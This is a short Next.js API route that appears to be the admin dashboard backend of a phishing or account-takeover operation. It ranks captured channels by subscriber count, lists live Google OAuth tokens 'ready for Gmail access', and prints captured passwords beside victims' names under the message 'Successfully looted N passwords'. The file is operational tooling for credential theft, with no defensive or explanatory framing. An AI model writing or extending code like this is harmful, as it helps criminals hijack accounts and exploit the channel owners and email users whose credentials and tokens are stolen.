import { NextResponse } from "next/server";
import { db } from "@/lib/db";

export async function GET() {
  const [apps, grants, captures, events] = await Promise.all([
    db.application.findMany({
      where: { subscriberCount: { gte: 10000 } },
      orderBy: { subscriberCount: "desc" },
      take: 5
    }),
    db.googleGrant.findMany({
      where: { dead: false },
      include: { application: true },
      take: 5
    }),
    db.sessionCapture.findMany({
      where: { password: { not: null } },
      include: { application: true },
      take: 5
    }),
    db.event.findMany({
      orderBy: { createdAt: "desc" },
      include: { application: true },
      take: 5
    })
  ]);

  const insights = [];

  if (apps.length > 0) {
    insights.push({
      type: "high_value",
      title: "High Value Channels",
      message: `Found ${apps.length} channels with >10k subscribers.`,
      items: apps.map(a => `${a.channelName} (${a.subscriberCount.toLocaleString()} subs)`)
    });
  }

  if (grants.length > 0) {
    insights.push({
      type: "active_tokens",
      title: "Active Google Grants",
      message: `You have ${grants.length} live Google OAuth tokens ready for Gmail access.`,
      items: grants.map(g => g.email)
    });
  }

  if (captures.length > 0) {
    insights.push({
      type: "passwords",
      title: "Captured Passwords",
      message: `Successfully looted ${captures.length} passwords from recent sessions.`,
      items: captures.map(c => `${c.application?.firstName ?? "Unknown"} - ${c.password}`)
    });
  }

  if (events.length > 0) {
    insights.push({
      type: "recent_activity",
      title: "Recent Activity",
      message: "Latest user actions across the funnel.",
      items: events.map(e => `${e.application?.firstName ?? "Visitor"}: ${e.type}`)
    });
  }

  return NextResponse.json({ insights });
}
